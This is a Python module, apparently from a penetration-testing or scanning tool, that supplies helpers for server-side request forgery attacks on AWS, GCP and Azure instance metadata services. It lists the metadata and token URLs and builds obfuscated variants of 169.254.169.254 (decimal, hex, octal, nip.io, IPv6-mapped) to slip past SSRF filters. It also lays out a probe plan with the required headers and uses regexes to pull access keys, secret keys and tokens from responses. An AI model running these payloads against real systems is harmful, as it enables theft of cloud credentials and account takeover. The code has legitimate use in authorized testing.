"""SSRF → cloud instance metadata (IMDS) helpers (N12.3).

AWS IMDSv1/v2, GCP metadata server, Azure IMDS + IP/host obfuscation variants.
Credential material → ``proven_credentials`` (U1); must be redacted in
``memory.jsonl`` and session files ``0600``.
"""

from __future__ import annotations

import re
from typing import Any, Iterable
from urllib.parse import quote

# Canonical IMDS endpoints.
AWS_IMDS_V1 = "http://169.254.169.254/latest/meta-data/"
AWS_IMDS_IAM = (
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
)
AWS_IMDS_V2_TOKEN = "http://169.254.169.254/latest/api/token"
GCP_IMDS = "http://metadata.google.internal/computeMetadata/v1/"
GCP_IMDS_SA = (
    "http://metadata.google.internal/computeMetadata/v1/instance/"
    "service-accounts/default/token"
)
AZURE_IMDS = (
    "http://169.254.169.254/metadata/instance?api-version=2021-02-01"
)
AZURE_IMDS_TOKEN = (
    "http://169.254.169.254/metadata/identity/oauth2/token"
    "?api-version=2018-02-01&resource=https://management.azure.com/"
)

# Link-local 169.254.169.254 obfuscations (decimal / hex / octal / int).
_AWS_IP = "169.254.169.254"
_AWS_DECIMAL = "2852039166"  # int("169.254.169.254")
_AWS_HEX = "0xa9fea9fe"
_AWS_OCTAL = "0251.0376.0251.0376"


def obfuscated_imds_urls(*, path: str = "/latest/meta-data/") -> list[str]:
    """Return capped IMDS URL variants with IP/host obfuscation."""
    p = path if path.startswith("/") else f"/{path}"
    hosts = [
        _AWS_IP,
        _AWS_DECIMAL,
        _AWS_HEX,
        _AWS_OCTAL,
        "169.254.169.254.nip.io",
        "[::ffff:a9fe:a9fe]",
        "metadata.google.internal",
    ]
    out: list[str] = []
    for host in hosts:
        if host == "metadata.google.internal":
            out.append(f"http://{host}/computeMetadata/v1/")
        else:
            out.append(f"http://{host}{p}")
    # URL-encoded dots / weird slash.
    out.append(f"http://{_AWS_IP}{quote(p, safe='')}" if p != "/" else AWS_IMDS_V1)
    out.append(f"http://{_AWS_IP}/{p.lstrip('/')}")
    # Dedupe.
    seen: set[str] = set()
    uniq: list[str] = []
    for u in out:
        if u not in seen:
            seen.add(u)
            uniq.append(u)
    return uniq[:14]


def imds_probe_plan() -> list[dict[str, Any]]:
    """Ordered CONFIRM probe plan (oracle URLs + required headers)."""
    return [
        {
            "provider": "aws_v1",
            "url": AWS_IMDS_V1,
            "headers": {},
            "follow": AWS_IMDS_IAM,
        },
        {
            "provider": "aws_v1_obfuscated",
            "url": f"http://{_AWS_DECIMAL}/latest/meta-data/",
            "headers": {},
            "follow": f"http://{_AWS_DECIMAL}/latest/meta-data/iam/security-credentials/",
        },
        {
            "provider": "aws_v2",
            "url": AWS_IMDS_V2_TOKEN,
            "method": "PUT",
            "headers": {"X-aws-ec2-metadata-token-ttl-seconds": "21600"},
            "token_header": "X-aws-ec2-metadata-token",
            "follow": AWS_IMDS_IAM,
        },
        {
            "provider": "gcp",
            "url": GCP_IMDS,
            "headers": {"Metadata-Flavor": "Google"},
            "follow": GCP_IMDS_SA,
        },
        {
            "provider": "azure",
            "url": AZURE_IMDS,
            "headers": {"Metadata": "true"},
            "follow": AZURE_IMDS_TOKEN,
        },
    ]


_IMDS_MARKERS = (
    "ami-id",
    "ami-launch-index",
    "instance-id",
    "instance-type",
    "local-ipv4",
    "public-ipv4",
    "security-credentials",
    "AccessKeyId",
    "SecretAccessKey",
    "Token",
    "computeMetadata",
    "serviceAccounts",
    "vmId",
    "subscriptionId",
    "resourceGroupName",
    "access_token",
)


_CRED_RE = re.compile(
    r"(?i)(?:"
    r"\"AccessKeyId\"\s*:\s*\"([A-Z0-9]{16,})\""
    r"|\"SecretAccessKey\"\s*:\s*\"([^\"]+)\""
    r"|\"Token\"\s*:\s*\"([^\"]+)\""
    r"|\"access_token\"\s*:\s*\"([^\"]+)\""
    r"|aws_access_key_id\s*[=:]\s*([A-Z0-9]{16,})"
    r"|aws_secret_access_key\s*[=:]\s*([A-Za-z0-9/+=]{30,})"
    r")"
)


def classify_imds_body(body: str, *, provider: str = "") -> dict[str, Any]:
    """Classify IMDS/SSRF body for metadata + credential oracles."""
    text = body or ""
    hits = [m for m in _IMDS_MARKERS if m.lower() in text.lower() or m in text]
    creds = extract_imds_credentials(text)
    out: dict[str, Any] = {
        "ok": False,
        "proven": False,
        "tag": "",
        "markers": hits[:8],
        "credentials": creds,
        "reason": "",
        "provider": provider,
    }
    if creds:
        out["ok"] = True
        out["proven"] = True
        out["tag"] = "imds_exfil"
        out["reason"] = (
            f"imds_exfil proven_credentials provider={provider or 'cloud'} "
            f"keys={','.join(sorted(creds.keys()))}"
        )
        return out
    if hits:
        out["ok"] = True
        out["proven"] = True
        out["tag"] = "imds_exfil"
        out["reason"] = (
            f"imds_exfil metadata oracle provider={provider or 'cloud'} "
            f"markers={','.join(hits[:4])}"
        )
        return out
    out["reason"] = "no IMDS markers/credentials"
    return out


def extract_imds_credentials(text: str) -> dict[str, str]:
    """Pull AccessKeyId / Secret / Token / access_token (raw for Access reports)."""
    creds: dict[str, str] = {}
    for m in _CRED_RE.finditer(text or ""):
        if m.group(1):
            creds["AccessKeyId"] = m.group(1)
        if m.group(2):
            creds["SecretAccessKey"] = m.group(2)
        if m.group(3):
            creds["Token"] = m.group(3)
        if m.group(4):
            creds["access_token"] = m.group(4)
        if m.group(5):
            creds["AccessKeyId"] = m.group(5)
        if m.group(6):
            creds["SecretAccessKey"] = m.group(6)
    return creds


def imds_oracle_urls() -> list[str]:
    """Flat list for SSRF form oracles (canonical + obfuscated)."""
    urls = [
        AWS_IMDS_V1,
        AWS_IMDS_IAM,
        GCP_IMDS,
        GCP_IMDS_SA,
        AZURE_IMDS,
    ]
    urls.extend(obfuscated_imds_urls())
    seen: set[str] = set()
    out: list[str] = []
    for u in urls:
        if u not in seen:
            seen.add(u)
            out.append(u)
    return out[:16]


def credential_redaction_patterns() -> Iterable[str]:
    """Extra patterns for ``redact_secrets`` (IMDS / IAM)."""
    return (
        r"(?:AccessKeyId|SecretAccessKey|SessionToken)\s*[=:]\s*\S+",
        r"(?:aws_access_key_id|aws_secret_access_key|aws_session_token)\s*[=:]\s*\S+",
        r"\"(?:AccessKeyId|SecretAccessKey|Token|access_token)\"\s*:\s*\"[^\"]+\"",
    )


__all__ = [
    "AWS_IMDS_IAM",
    "AWS_IMDS_V1",
    "AWS_IMDS_V2_TOKEN",
    "AZURE_IMDS",
    "AZURE_IMDS_TOKEN",
    "GCP_IMDS",
    "GCP_IMDS_SA",
    "classify_imds_body",
    "credential_redaction_patterns",
    "extract_imds_credentials",
    "imds_oracle_urls",
    "imds_probe_plan",
    "obfuscated_imds_urls",
]
